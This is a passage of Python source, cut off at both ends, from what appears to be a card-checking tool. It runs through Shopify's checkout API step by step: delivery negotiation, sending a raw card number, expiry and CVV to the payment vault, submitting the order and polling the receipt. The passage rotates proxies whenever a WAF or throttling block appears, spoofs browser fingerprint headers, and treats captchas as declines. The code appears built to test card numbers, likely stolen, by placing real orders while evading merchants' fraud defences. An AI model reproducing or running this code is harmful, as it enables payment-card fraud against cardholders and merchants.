                    rtype = result.get("__typename", "")
                    if rtype != "Throttled":
                        _thr_ok = True
                        break
                if not _thr_ok:
                    return False, "Throttled", gateway, variant_price_fallback, currency
            if rtype == "NegotiationResultFailed":
                print(f"\n[P1] ❌ NegotiationResultFailed — FULL RESPONSE:")
                print(json.dumps(resp_json, indent=2)[:1500]) # Print first 1500 chars

                errors = result.get("errors") or []
                for err in errors:
                    print(f"[P1] ⚠️ Error Code: {err.get('code')} | Message: {err.get('localizedMessage')}")

                real_err = extract_real_error_from_text(resp_text)

                # 🔥 FIX: cold checkout sessions can reject the first proposal with
                # INVALID_VARIABLE (an unmapped/unsynced negotiation field on the raw
                # cold session). It is a store/session quirk, NOT a card verdict. Retry
                # the proposal once in-session so we surface the real auth result.
                _err_upper = (str(real_err) or "").upper()
                if "INVALID_VARIABLE" in _err_upper and not _invalid_var_retried:
                    _invalid_var_retried = True
                    print("[P1] 🔁 INVALID_VARIABLE cold-session — retrying proposal in-session")
                    await asyncio.sleep(0.8)
                    # Drop any half-populated negotiation state so the retry is clean
                    proposal_variables.pop("checkpointData", None)
                    proposal_variables["queueToken"] = queueToken or ""
                    response, resp_text = await gql(
                        session, "Proposal", headers, proposal_payload, proxy,
                        checkout_html=text, checkout_origin=checkout_origin,
                        build_id=build_id, profile=profile)
                    if resp_text == "Change Proxy":
                        return False, "Change Proxy", gateway, variant_price_fallback, currency
                    if is_waf_block(resp_text):
                        return False, "Change Proxy (WAF on P1-retry)", gateway, variant_price_fallback, currency
                    try:
                        resp_json = json.loads(resp_text)
                    except json.JSONDecodeError:
                        if looks_like_block_or_throttle(resp_text):
                            return False, "Change Proxy", gateway, variant_price_fallback, currency
                        return False, "Failed to parse proposal response", gateway, variant_price_fallback, currency
                    if "errors" in resp_json:
                        return False, f"GraphQL Error: {resp_json['errors'][0].get('message', 'unknown')}", \
                               gateway, variant_price_fallback, currency
                    result = (resp_json.get("data", {}).get("session", {})
                              .get("negotiate", {}).get("result", {})) or {}
                    rtype = result.get("__typename", "")
                    if rtype == "NegotiationResultFailed":
                        real_err = extract_real_error_from_text(resp_text)
                        return False, real_err or "NEGOTIATION_FAILED", gateway, variant_price_fallback, currency
                    checkpoint_data = result.get("checkpointData")
                    if result.get("queueToken"):
                        queueToken = result["queueToken"]
                        headers["x-checkout-queue-token"] = queueToken
                        proposal_variables["queueToken"] = queueToken
                    if checkpoint_data:
                        proposal_variables["checkpointData"] = checkpoint_data
                    seller = result.get("sellerProposal") or {}
                    _d = seller.get("delivery") or {}
                    dtype = _d.get("__typename", "")
                    print(f"[P1-retry] ✅ dtype={dtype!r}")
                else:
                    return False, real_err or "NEGOTIATION_FAILED", gateway, variant_price_fallback, currency

            checkpoint_data = result.get("checkpointData")
            if result.get("queueToken"):
                queueToken = result["queueToken"]
                headers["x-checkout-queue-token"] = queueToken
                proposal_variables["queueToken"] = queueToken
            if checkpoint_data:
                proposal_variables["checkpointData"] = checkpoint_data

            seller = result.get("sellerProposal") or {}
            _cap = extract_captcha_challenge(seller)
            if _cap and _cap[0] not in (None, "PENDING"):
                print(f"[captcha] ⚠️ P1 captcha provider={_cap[0]}")
                return False, "CARD_DECLINED", gateway, variant_price_fallback, currency

            # 🔥 FIX: Extract stableId from buyerProposal (Shopify generates it)
            buyer_prop = result.get("buyerProposal") or {}
            buyer_merch_lines = (buyer_prop.get("merchandise") or {}).get("merchandiseLines") or []
            if buyer_merch_lines and isinstance(buyer_merch_lines[0], dict):
                _bsid = buyer_merch_lines[0].get("stableId")
                if _bsid:
                    negotiated_stable_id = _bsid
            
            # Also check sellerProposal just in case
            merch_lines = (seller.get("merchandise") or {}).get("merchandiseLines") or []
            if merch_lines and isinstance(merch_lines[0], dict):
                _msid = merch_lines[0].get("stableId")
                if _msid: 
                    negotiated_stable_id = _msid

            delivery_data = seller.get("delivery") or {}
            dtype = delivery_data.get("__typename", "")
            _fl = (delivery_data.get("deliveryLines") or [{}])[0] or {}
            
            _sid = extract_merch_stable_id(_fl)
            if _sid: negotiated_stable_id = _sid
            
            _rs = extract_requires_shipping(_fl)
            _h, _ = resolve_delivery_strategy(_fl)
            if _h: delivery_strategy = _h

            _is_ship_req = seller.get("isShippingRequired")
            if dtype == "FilledDeliveryTerms" and _is_ship_req is False:
                no_delivery_mode = True
            elif dtype == "FilledDeliveryTerms" and _rs is False:
                no_delivery_mode = True

            print(f"[proposal#1] ⏱{time.time()-t0:.2f}s dtype={dtype!r} "
                  f"strat={delivery_strategy!r} ship_req={_rs} no_delivery={no_delivery_mode}")

            # 🔥 FIX: Print raw response for debugging if dtype is UnavailableTerms
            if dtype == "UnavailableTerms":
                print(f"[P1] ⚠️ UnavailableTerms — FULL RESPONSE:")
                print(json.dumps(resp_json, indent=2)[:2000])

            if dtype == "PendingTerms":
                await asyncio.sleep(1.5)
                response, resp_text = await gql(
                    session, "Proposal", headers, proposal_payload, proxy,
                    checkout_html=text, checkout_origin=checkout_origin,
                    build_id=build_id, profile=profile)
                if resp_text == "Change Proxy":
                    return False, "Change Proxy", gateway, variant_price_fallback, currency
                _log_aux_signals("P1-retry", resp_text)
                if is_waf_block(resp_text):
                    return False, "Change Proxy (WAF on P1-retry)", gateway, variant_price_fallback, currency
                if is_captcha_required(resp_text):
                    return False, "CARD_DECLINED", gateway, variant_price_fallback, currency
                try:
                    pj = json.loads(resp_text)
                    _r = (pj.get("data", {}).get("session", {})
                          .get("negotiate", {}).get("result", {})) or {}
                    if _r.get("queueToken"):
                        queueToken = _r["queueToken"]
                        headers["x-checkout-queue-token"] = queueToken
                        proposal_variables["queueToken"] = queueToken
                    if _r.get("checkpointData"):
                        checkpoint_data = _r["checkpointData"]
                        proposal_variables["checkpointData"] = checkpoint_data
                    seller = _r.get("sellerProposal") or {}
                    delivery_data = seller.get("delivery") or {}
                    dtype = delivery_data.get("__typename", "")
                    _fl = (delivery_data.get("deliveryLines") or [{}])[0] or {}
                    _h, _ = resolve_delivery_strategy(_fl)
                    if _h: delivery_strategy = _h
                    _sid = extract_merch_stable_id(_fl)
                    if _sid: negotiated_stable_id = _sid
                except Exception:
                    pass

            # 🔥 FIX: If Shopify reports delivery Unavailable but the item is
            # marked shipping-required, retry the proposal asking for a NONE
            # delivery method. Some "digital/physical mix" stores only resolve
            # a total under a digital-style line; blindly waiting yields
            # TOTAL_NOT_RESOLVED / DELIVERY_UNAVAILABLE forever.
            if dtype == "UnavailableTerms" and not no_delivery_mode:
                try:
                    _none_payload = {
                        "variables": {
                            **proposal_variables,
                            "delivery": {
                                "deliveryLines": [_delivery_none_line(negotiated_stable_id)],
                                "noDeliveryRequired": [],
                                "useProgressiveRates": True,
                                "prefetchShippingRatesStrategy": None,
                                "interfaceFlow": "SHOPIFY",
                                "supportsSplitShipping": True,
                            },
                        },
                        "operationName": "Proposal",
                    }
                    _r_none, _nresp_text = await gql(
                        session, "Proposal", headers, _none_payload, proxy,
                        checkout_html=text, checkout_origin=checkout_origin,
                        build_id=build_id, profile=profile)
                    _nt = _nresp_text
                    if not _nt or _nt == "Change Proxy":
                        raise ValueError("none-retry no body")
                    _nj = json.loads(_nt)
                    _nr = (_nj.get("data", {}).get("session", {})
                           .get("negotiate", {}).get("result", {})) or {}
                    _ns = _nr.get("sellerProposal") or {}
                    _nd = _ns.get("delivery") or {}
                    _ndt = _nd.get("__typename", "")
                    _nct = (_positive_amount((_ns.get("checkoutTotal") or {}).get("value", {}).get("amount"))
                            or _positive_amount((_ns.get("total") or {}).get("value", {}).get("amount")))
                    print(f"[P1-none] dtype={_ndt!r} total={_nct!r}")
                    if _ndt == "FilledDeliveryTerms" or _nct:
                        no_delivery_mode = True
                        if _nr.get("queueToken"):
                            queueToken = _nr["queueToken"]
                            headers["x-checkout-queue-token"] = queueToken
                            proposal_variables["queueToken"] = queueToken
                        if _nr.get("checkpointData"):
                            checkpoint_data = _nr["checkpointData"]
                            proposal_variables["checkpointData"] = checkpoint_data
                        _namt = _extract_amounts_from_seller(_ns)
                        if _namt["checkout_total"]: checkout_total = _namt["checkout_total"]
                        if _namt["total"]: total_amount = _namt["total"]
                        if _namt["payment_identifier"]: payment_identifier = _namt["payment_identifier"]
                        if _namt["gateway"]: gateway = _namt["gateway"]
                        if _namt["payment_stable_id"]: payment_stable_id = _namt["payment_stable_id"]
                        if _namt["payment_due_at"] is not None: payment_due_at = _namt["payment_due_at"]
                        if _namt["payment_special"]: payment_special = _namt["payment_special"]
                        if _namt["flexibility_terms"]: flexibility_terms = _namt["flexibility_terms"]
                        delivery_unavailable = False
                except Exception as _e_none:
                    print(f"[P1-none] skip: {str(_e_none)[:80]}")

            if no_delivery_mode:
                active_delivery_input = {
                    "deliveryLines": [_delivery_none_line(negotiated_stable_id)],
                    "noDeliveryRequired": [],
                    "useProgressiveRates": True,
                    "prefetchShippingRatesStrategy": None,
                    "interfaceFlow": "SHOPIFY",
                    "supportsSplitShipping": True,
                }
            else:
                # 🔥 FIX: Use the stableId from buyerProposal
                delivery_line = {
                    "destination": {"streetAddress": dict(billing_street)},
                    "targetMerchandiseLines": _delivery_target(negotiated_stable_id),
                    "deliveryMethodTypes": ["SHIPPING"],
                    "expectedTotalPrice": {"any": True},
                    "destinationChanged": True
                }
                if delivery_strategy:
                    delivery_line["selectedDeliveryStrategy"] = {
                        "deliveryStrategyByHandle": {
                            "handle": delivery_strategy, 
                            "customDeliveryRate": False
                        },
                        "options": {}
                    }
                else:
                    delivery_line["selectedDeliveryStrategy"] = {
                        "deliveryStrategyMatchingConditions": {
                            "estimatedTimeInTransit": {"any": True}, 
                            "shipments": {"any": True}
                        }, 
                        "options": {}
                    }

                active_delivery_input = {
                    "deliveryLines": [delivery_line],
                    "noDeliveryRequired": [],
                    "useProgressiveRates": True,
                    "prefetchShippingRatesStrategy": None,
                    "interfaceFlow": "SHOPIFY",
                    "supportsSplitShipping": True,
                }

            proposal_variables["delivery"] = active_delivery_input
            proposal_variables["payment"]["billingAddress"] = {"streetAddress": dict(billing_street)}
            response, resp_text = await gql(
                session, "Proposal", headers, proposal_payload, proxy,
                checkout_html=text, checkout_origin=checkout_origin,
                build_id=build_id, profile=profile)

            if resp_text == "Change Proxy":
                return False, "Change Proxy", gateway, variant_price_fallback, currency
            _log_aux_signals("P2", resp_text)
            if is_waf_block(resp_text):
                return False, "Change Proxy (WAF on P2)", gateway, variant_price_fallback, currency
            if is_captcha_required(resp_text):
                return False, "CARD_DECLINED", gateway, variant_price_fallback, currency

            try:
                _dj = json.loads(resp_text)
            except Exception:
                if _looks_like_connection_error(resp_text):
                    return False, "Change Proxy", gateway, variant_price_fallback, currency
                return False, "Delivery parse error", gateway, variant_price_fallback, currency
            if "errors" in _dj:
                return False, f"Delivery error: {_dj['errors'][0].get('message')}", \
                       gateway, variant_price_fallback, currency

            _r2 = (_dj.get("data", {}).get("session", {})
                   .get("negotiate", {}).get("result", {})) or {}
            _s2 = _r2.get("sellerProposal") or {}

            _cap2 = extract_captcha_challenge(_s2)
            if _cap2 and _cap2[0] not in (None, "PENDING"):
                return False, "CARD_DECLINED", gateway, variant_price_fallback, currency

            if _r2.get("queueToken"):
                queueToken = _r2["queueToken"]
                headers["x-checkout-queue-token"] = queueToken
                proposal_variables["queueToken"] = queueToken
            if _r2.get("checkpointData"):
                checkpoint_data = _r2["checkpointData"]
                proposal_variables["checkpointData"] = checkpoint_data

            amt = _extract_amounts_from_seller(_s2)
            checkout_total = amt["checkout_total"]; total_amount = amt["total"]
            payment_identifier = amt["payment_identifier"] or None
            if amt["gateway"]: gateway = amt["gateway"]
            payment_stable_id = amt["payment_stable_id"]
            payment_due_at = amt["payment_due_at"]
            payment_special = amt["payment_special"]
            flexibility_terms = amt["flexibility_terms"]
            delivery_unavailable = ((_s2.get("delivery") or {}).get("__typename") == "UnavailableTerms")

            print(f"[amount] P2: checkout={checkout_total!r} total={total_amount!r}")

            _needs_total_poll = (_positive_amount(checkout_total) is None
                                 and _positive_amount(total_amount) is None)
            if _needs_total_poll:
                for _tp in range(P2_TOTAL_POLL_MAX):
                    await asyncio.sleep(min(1.0 + 0.2 * _tp, 2.5))
                    response, resp_text = await gql(
                        session, "Proposal", headers, proposal_payload, proxy,
                        checkout_html=text, checkout_origin=checkout_origin,
                        build_id=build_id, profile=profile)
                    if resp_text == "Change Proxy":
                        return False, "Change Proxy", gateway, variant_price_fallback, currency
                    _log_aux_signals(f"P2-poll#{_tp+1}", resp_text)
                    if is_waf_block(resp_text):
                        return False, "Change Proxy (WAF on total-poll)", gateway, variant_price_fallback, currency
                    if is_captcha_required(resp_text):
                        return False, "CARD_DECLINED", gateway, variant_price_fallback, currency
                    try:
                        _pj = json.loads(resp_text)
                        _r_tp = (_pj.get("data", {}).get("session", {})
                                 .get("negotiate", {}).get("result", {})) or {}
                        _s_tp = _r_tp.get("sellerProposal") or {}
                        if _r_tp.get("queueToken"):
                            queueToken = _r_tp["queueToken"]
                            headers["x-checkout-queue-token"] = queueToken
                            proposal_variables["queueToken"] = queueToken
                        if _r_tp.get("checkpointData"):
                            checkpoint_data = _r_tp["checkpointData"]
                            proposal_variables["checkpointData"] = checkpoint_data
                        amt = _extract_amounts_from_seller(_s_tp)
                        if amt["checkout_total"]: checkout_total = amt["checkout_total"]
                        if amt["total"]: total_amount = amt["total"]
                        if amt["payment_identifier"]: payment_identifier = amt["payment_identifier"]
                        if amt["gateway"]: gateway = amt["gateway"]
                        if amt["payment_stable_id"]: payment_stable_id = amt["payment_stable_id"]
                        if amt["payment_due_at"]: payment_due_at = amt["payment_due_at"]
                        if amt["payment_special"]: payment_special = amt["payment_special"]
                        if amt["flexibility_terms"]: flexibility_terms = amt["flexibility_terms"]
                        delivery_unavailable = ((_s_tp.get("delivery") or {}).get("__typename") == "UnavailableTerms")
                        if _positive_amount(checkout_total) or _positive_amount(total_amount):
                            break
                    except Exception as e:
                        print(f"[amount] poll {_tp+1} parse: {str(e)[:80]}")
                        continue

            final_total = (_positive_amount(checkout_total) or _positive_amount(total_amount))
            if final_total is None:
                # Total stayed an AnyConstraint => Shopify never resolved
                # delivery terms (usually `UnavailableTerms` because the
                # shipping address/market can't ship this item). Surface
                # that instead of a blind TOTAL_NOT_RESOLVED.
                if delivery_unavailable:
                    return False, "DELIVERY_UNAVAILABLE", gateway, variant_price_fallback, currency
                return False, "TOTAL_NOT_RESOLVED", gateway, variant_price_fallback, currency
            try: final_total = f"{float(final_total):.2f}"
            except (ValueError, TypeError): pass

            print(f"[amount] final: total={final_total} {currency}")
            # Report the REAL checkout total (actual cost charged, incl shipping/tax).
            report_total = final_total

            if not payment_identifier:
                return False, "No valid payment method", gateway, report_total, currency

            # ── Vault ─────────────────────────────────────────────────────
            cc_digits = _cc_digits(cc)
            cc_spaced = " ".join([cc_digits[i:i+4] for i in range(0, len(cc_digits), 4)])
            vault_payload = {
                "credit_card": {
                    "number": cc_spaced, "month": int(mes), "year": int(ano),
                    "verification_value": cvv, "start_month": None, "start_year": None,
                    "issue_number": "", "name": f"{firstName} {lastName}",
                },
                "payment_session_scope": ourl.replace('https://', '').replace('http://', '').replace('www.', ''),
            }
            vault_referer = (f"https://checkout.pci.shopifyinc.com/build/"
                             f"{pci_build}/number-ltr.html?identifier=&locationURL=")

            vh = {
                "accept": "application/json",
                "content-type": "application/json",
                "origin": "https://checkout.pci.shopifyinc.com",
                "referer": vault_referer,
                "user-agent": ua,
                "sec-ch-ua": profile["sec_ch_ua"],
                "sec-ch-ua-mobile": profile["mobile"],
                "sec-ch-ua-platform": profile["platform"],
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
            }
            if ident_sig:
                vh["shopify-identification-signature"] = ident_sig

            token = None; last_err = None
            for _attempt in range(2):
                try:
                    r_v = await session.post(
                        "https://checkout.pci.shopifyinc.com/sessions",
                        json=vault_payload, headers=vh, proxy=proxy,
                        timeout=VAULT_TIMEOUT)
                    if r_v.status_code == 429:
                        await asyncio.sleep(_throttle_wait(r_v, 3.0)); continue
                    if r_v.status_code not in (200, 201):
                        last_err = f"PCI HTTP {r_v.status_code}"
                        await asyncio.sleep(0.8); continue
                    try: token = r_v.json().get("id")
                    except Exception:
                        last_err = "PCI bad JSON"; await asyncio.sleep(1.0); continue
                    if token: break
                    last_err = "PCI id missing"; await asyncio.sleep(0.8)
                except Exception as e:
                    last_err = f"PCI error: {e}"; await asyncio.sleep(1.0)
            if not token:
                if last_err and _looks_like_connection_error(last_err):
                    return False, "Change Proxy", gateway, report_total, currency
                return False, last_err or "PCI failed", gateway, report_total, currency
            print(f"[vault] ✅ {time.time()-t0:.2f}s token={token[:30]}...")

            # ── P3 ────────────────────────────────────────────────────────
            p3_line = {
                "paymentMethod": _payment_method_wrapper({
                    "paymentMethodIdentifier": payment_identifier,
                    "sessionId": token,
                    "billingAddress": {"streetAddress": dict(billing_street)},
                    "cardSource": None}),
                "amount": {"any": True}, "dueAt": None,
            }
            proposal_variables["delivery"] = active_delivery_input
            proposal_variables["payment"] = {
                "totalAmount": {"any": True},
                "paymentLines": [p3_line],
                "billingAddress": {"streetAddress": dict(billing_street)},
                "creditCardBin": _cc_bin(cc),
                "allowStoreCredit": False,
            }

            response, resp_text3 = await gql(
                session, "Proposal", headers, proposal_payload, proxy,
                checkout_html=text, checkout_origin=checkout_origin,
                build_id=build_id, profile=profile)

            if resp_text3 == "Change Proxy":
                return False, "Change Proxy", gateway, report_total, currency
            _log_aux_signals("P3", resp_text3)
            if is_waf_block(resp_text3):
                return False, "Change Proxy (WAF on P3)", gateway, report_total, currency
            if is_captcha_required(resp_text3):
                return False, "CARD_DECLINED", gateway, report_total, currency

            try:
                _p3_json = json.loads(resp_text3)
                _p3_result = (_p3_json.get("data", {}).get("session", {})
                              .get("negotiate", {}).get("result", {})) or {}
                if _p3_result.get("queueToken"):
                    queueToken = _p3_result["queueToken"]
                    headers["x-checkout-queue-token"] = queueToken
                    proposal_variables["queueToken"] = queueToken
                if _p3_result.get("checkpointData"):
                    checkpoint_data = _p3_result["checkpointData"]
                    proposal_variables["checkpointData"] = checkpoint_data
                _p3_seller = _p3_result.get("sellerProposal") or {}
                _cap3 = extract_captcha_challenge(_p3_seller)
                if _cap3 and _cap3[0] not in (None, "PENDING"):
                    return False, "CARD_DECLINED", gateway, report_total, currency
                amt3 = _extract_amounts_from_seller(_p3_seller)
                if amt3["payment_identifier"]: payment_identifier = amt3["payment_identifier"]
                if amt3["gateway"]: gateway = amt3["gateway"]
                if amt3["payment_stable_id"]: payment_stable_id = amt3["payment_stable_id"]
                if amt3["payment_due_at"] is not None: payment_due_at = amt3["payment_due_at"]
                if amt3["payment_special"]: payment_special = amt3["payment_special"]
                if amt3["flexibility_terms"]: flexibility_terms = amt3["flexibility_terms"]
                new_total = (_positive_amount(amt3["checkout_total"])
                             or _positive_amount(amt3["total"]))
                if new_total:
                    try: final_total = f"{float(new_total):.2f}"
                    except (ValueError, TypeError): pass
                print(f"[proposal#3] ✅ {time.time()-t0:.2f}s total={final_total} "
                      f"stableId={payment_stable_id}")
            except Exception as e:
                print(f"[proposal#3] ⚠️ parse: {str(e)[:120]}")

            # ── Submit ────────────────────────────────────────────────────
            payment_line = {
                "paymentMethod": _payment_method_wrapper({
                    "paymentMethodIdentifier": payment_identifier,
                    "sessionId": token,
                    "billingAddress": {"streetAddress": dict(billing_street)},
                    "cardSource": None}),
                "amount": _money(final_total, currency),
                "dueAt": payment_due_at,
            }
            if payment_stable_id: payment_line["stableId"] = payment_stable_id
            if payment_special: payment_line["specialInstructions"] = payment_special

            payment_block = {
                "totalAmount": {"any": True},
                "paymentLines": [payment_line],
                "billingAddress": {"streetAddress": dict(billing_street)},
                "creditCardBin": _cc_bin(cc),
                "allowStoreCredit": False,
            }

            submit_input = {
                "sessionInput": {"sessionToken": sst},
                "queueToken": queueToken or "",
                "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                "delivery": active_delivery_input,
                "merchandise": {"merchandiseLines": [{
                    "stableId": negotiated_stable_id or "1",
                    "merchandise": {"productVariantReference": {
                        "id": f"gid://shopify/ProductVariantMerchandise/{merch}",
                        "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                        "properties": [], "sellingPlanId": None, "sellingPlanDigest": None}},
                    "quantity": {"items": {"value": 1}},
                    "expectedTotalPrice": {"any": True},
                    "lineComponentsSource": None, "lineComponents": []}]},
                "memberships": {"memberships": []},
                "payment": payment_block,
                "buyerIdentity": {
                    "customer": {"presentmentCurrency": currency, "countryCode": country_code},
                    "email": email, "emailChanged": False,
                    "phoneCountryCode": country_code,
                    "marketingConsent": [{"email": {"consentState": "DECLINED", "value": email}}],
                    "messagingMarketingConsent": {
                        "consentState": "DECLINED",
                        "countryCode": country_code,
                        "disclosureCountryCode": country_code,
                    },
                    "shopPayOptInPhone": {"number": "", "countryCode": country_code},
                    "rememberMe": False},
                "tip": {"tipLines": []},
                "taxes": {"proposedAllocations": None,
                          "proposedTotalAmount": {"any": True},
                          "proposedTotalIncludedAmount": None,
                          "proposedMixedStateTotalAmount": None,
                          "proposedExemptions": []},
                "note": {"message": None, "customAttributes": []},
                "localizationExtension": {"fields": []},
                "shopPayArtifact": {"optIn": {"vaultEmail": "", "vaultPhone": "",
                                              "optInSource": "REMEMBER_ME"}},
                "nonNegotiableTerms": None,
                "scriptFingerprint": {"signature": script_sig,
                                      "signatureUuid": script_sig_uuid,
                                      "lineItemScriptChanges": [],
                                      "paymentScriptChanges": [],
                                      "shippingScriptChanges": []},
                "optionalDuties": {"buyerRefusesDuties": False},
                "cartMetafields": [],
            }
            if checkpoint_data:
                submit_input["checkpointData"] = checkpoint_data
            if transformer_fp_v2:
                submit_input["transformerFingerprintV2"] = transformer_fp_v2

            submit_payload = {
                "variables": {
                    "input": submit_input,
                    "attemptToken": attempt_token,
                },
                "operationName": "SubmitForCompletion",
                "query": RAW_SUBMIT_MUTATION
            }
            print(f"[submit] ⏱{time.time()-t0:.2f}s amount={final_total} {currency}")

            # 🔥 FIX: Raw GraphQL endpoint (not persisted)
            raw_url = f"https://{checkout_origin}/checkouts/unstable/graphql"
            try:
                response = await session.post(raw_url, params={"operationName": "SubmitForCompletion"},
                                              headers=headers, json=submit_payload, proxy=proxy, timeout=45)
                submit_text = response.text
            except Exception as e:
                return False, f"Change Proxy", gateway, report_total, currency

            if submit_text == "Change Proxy":
                return False, "Change Proxy", gateway, report_total, currency
            _log_aux_signals("submit", submit_text)
            if is_waf_block(submit_text):
                return False, "Change Proxy (WAF on submit)", gateway, report_total, currency
            if is_captcha_required(submit_text):
                return False, "CARD_DECLINED", gateway, report_total, currency

            if ("TAX_NEW_TAX_MUST_BE_ACCEPTED" in submit_text
                    or "Your order total has changed" in submit_text
                    or "TOTAL_NEW_TOTAL_MUST_BE_ACCEPTED" in submit_text):
                print(f"[submit] ⛔ tax/total changed — re-fetching P2 and resubmitting")
                await asyncio.sleep(1.5)
                response, resp_text = await gql(
                    session, "Proposal", headers, proposal_payload, proxy,
                    checkout_html=text, checkout_origin=checkout_origin,
                    build_id=build_id, profile=profile)
                if resp_text == "Change Proxy":
                    return False, "Change Proxy", gateway, report_total, currency
                _log_aux_signals("tax-retry-proposal", resp_text)
                if is_waf_block(resp_text):
                    return False, "Change Proxy (WAF on tax-retry)", gateway, report_total, currency
                if is_captcha_required(resp_text):
                    return False, "CARD_DECLINED", gateway, report_total, currency
                try:
                    _rj = json.loads(resp_text)
                    _r_rt = (_rj.get("data", {}).get("session", {})
                             .get("negotiate", {}).get("result", {})) or {}
                    _s_rt = _r_rt.get("sellerProposal") or {}
                    if _r_rt.get("queueToken"):
                        queueToken = _r_rt["queueToken"]
                        headers["x-checkout-queue-token"] = queueToken
                    if _r_rt.get("checkpointData"):
                        checkpoint_data = _r_rt["checkpointData"]
                    amt = _extract_amounts_from_seller(_s_rt)
                    new_total = (_positive_amount(amt["checkout_total"])
                                 or _positive_amount(amt["total"]) or final_total)
                    if amt["payment_due_at"] is not None: payment_due_at = amt["payment_due_at"]
                    if amt["payment_stable_id"]: payment_stable_id = amt["payment_stable_id"]
                    if amt["payment_special"]: payment_special = amt["payment_special"]
                    try: final_total = f"{float(new_total):.2f}"
                    except (ValueError, TypeError): pass
                    submit_input["payment"]["totalAmount"] = {"any": True}
                    submit_input["payment"]["paymentLines"][0]["amount"] = _money(final_total, currency)
                    submit_input["payment"]["paymentLines"][0]["dueAt"] = payment_due_at
                    if payment_stable_id:
                        submit_input["payment"]["paymentLines"][0]["stableId"] = payment_stable_id
                    if payment_special:
                        submit_input["payment"]["paymentLines"][0]["specialInstructions"] = payment_special
                    if checkpoint_data:
                        submit_input["checkpointData"] = checkpoint_data
                    if queueToken:
                        submit_input["queueToken"] = queueToken
                    response, submit_text = await gql(
                        session, "SubmitForCompletion", headers, submit_payload, proxy,
                        checkout_html=text, checkout_origin=checkout_origin,
                        build_id=build_id, profile=profile)
                    if submit_text == "Change Proxy":
                        return False, "Change Proxy", gateway, report_total, currency
                    _log_aux_signals("submit-tax-retry", submit_text)
                    if is_captcha_required(submit_text):
                        return False, "CARD_DECLINED", gateway, report_total, currency
                except Exception as e:
                    print(f"[submit] tax-retry error: {str(e)[:120]}")
                    real_err = extract_real_error_from_text(submit_text)
                    return False, real_err or "TAX_CHANGED", gateway, report_total, currency

            if "The requested payment method is not available." in submit_text:
                return False, "Payment method not available", gateway, report_total, currency

            try:
                sjr = json.loads(submit_text)
            except json.JSONDecodeError:
                if _looks_like_connection_error(submit_text) or looks_like_block_or_throttle(submit_text):
                    return False, "Change Proxy", gateway, report_total, currency
                real_err = extract_real_error_from_text(submit_text)
                return False, real_err or "Bad submit response", gateway, report_total, currency
            if "errors" in sjr:
                real_err = extract_real_error_from_text(submit_text)
                return False, real_err or "Submit GraphQL error", gateway, report_total, currency

            submit_data = sjr.get("data", {}).get("submitForCompletion", {}) or {}
            result_type = submit_data.get("__typename", "")

            _receipt = submit_data.get("receipt", {}) or {}
            print(f"[submit] result_type={result_type!r} "
                  f"receipt_typename={_receipt.get('__typename')!r} "
                  f"rid={(str(_receipt.get('id') or ''))[:50]}")

            total_price = final_total
            rid = None
            if result_type in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
                receipt_obj = _receipt
                if receipt_obj.get("__typename") == "ProcessedReceipt":
                    tap = (receipt_obj.get("purchaseOrder") or {}).get("totalAmountToPay") or {}
                    if tap.get("amount") is not None: total_price = str(tap["amount"])
                    if tap.get("currencyCode"): currency = tap["currencyCode"]
                    return True, "ORDER_PAID", gateway, report_total, currency
                rid = receipt_obj.get("id")
            elif result_type == "SubmitRejected":
                _errs = submit_data.get("errors", []) or []
                if _errs:
                    e = _errs[0]
                    code = e.get("code", "") or "SUBMIT_REJECTED"
                    detail = (e.get("localizedMessage")
                              or e.get("nonLocalizedMessage") or e.get("message", ""))
                    if isinstance(detail, dict): detail = json.dumps(detail)
                    return False, (f"{code}: {detail}" if detail else code), \
                           gateway, report_total, currency
                return False, "SUBMIT_REJECTED", gateway, report_total, currency
            elif result_type == "SubmitFailed":
                return False, str(submit_data.get("reason", "SUBMIT_FAILED")), \
                       gateway, report_total, currency
            elif result_type == "TooManyRequests":
                return False, "TOO_MANY_REQUESTS", gateway, report_total, currency
            elif result_type == "Throttled":
                wait = _safe_poll_seconds(submit_data.get("pollAfter"))
                await asyncio.sleep(max(wait, 1.5))
                return False, "Throttled", gateway, report_total, currency
            elif result_type == "CheckpointDenied":
                return False, "CheckpointDenied", gateway, report_total, currency

            if not rid:
                real_err = extract_real_error_from_text(submit_text)
                return False, real_err or f"No receipt ({result_type})", \
                       gateway, report_total, currency

            # ── Poll ──────────────────────────────────────────────────────
            poll_payload = {
                "variables": {"receiptId": rid},
                "operationName": "PollForReceipt",
                "query": RAW_POLL_QUERY,
            }
            print(f"[poll] receipt rid={rid[:40] if rid else 'None'}")

            last_server_delay = None
            for i in range(RECEIPT_POLL_MAX + 2):
                if i == 0:
                    await asyncio.sleep(2.0)
                else:
                    if last_server_delay is not None:
                        await asyncio.sleep(last_server_delay + 0.2)
                    else:
                        await asyncio.sleep(min(1.2 + 0.35 * i, 3.5))

                try:
                    poll_resp = await session.post(raw_url, headers=headers, json=poll_payload, proxy=proxy, timeout=20)
                    final_text = poll_resp.text
                    response = poll_resp
                except Exception:
                    final_text = '{"errors":[{"message":"poll timeout"}]}'
                    response = None

                if final_text == "Change Proxy":
                    return False, "Change Proxy", gateway, report_total, currency
                if response is not None and response.status_code == 429:
                    await asyncio.sleep(_throttle_wait(response, RECEIPT_POLL_DELAY))
                    continue
                _log_aux_signals(f"poll#{i+1}", final_text)
                if is_waf_block(final_text):
                    print(f"[poll] ⚠️ WAF on poll {i+1}")
                    await asyncio.sleep(3.5)
                    continue
                # Parse JSON first, check receipt type BEFORE captcha/error checks
                try:
                    pj = json.loads(final_text)
                except json.JSONDecodeError:
                    if _looks_like_connection_error(final_text):
                        return False, "Change Proxy", gateway, report_total, currency
                    # Non-JSON response — only then check for actual CAPTCHA
                    if is_captcha_required(final_text):
                        return False, "CARD_DECLINED", gateway, report_total, currency
                    continue

                rd = pj.get("data", {}).get("receipt", {}) or {}
                if isinstance(rd, dict) and rd.get("pollDelay") is not None:
                    try: last_server_delay = float(rd["pollDelay"]) / 1000.0
                    except (ValueError, TypeError): pass

                tn = rd.get("__typename", "")
                print(f"[poll] {i+1} type={tn}")
                if tn == "ProcessedReceipt":
                    tap = (rd.get("purchaseOrder") or {}).get("totalAmountToPay") or {}
                    if tap.get("amount") is not None: total_price = str(tap["amount"])
                    if tap.get("currencyCode"): currency = tap["currencyCode"]
                    return True, "ORDER_PAID", gateway, report_total, currency
                if tn == "FailedReceipt":
                    err = rd.get("processingError", {}) or {}
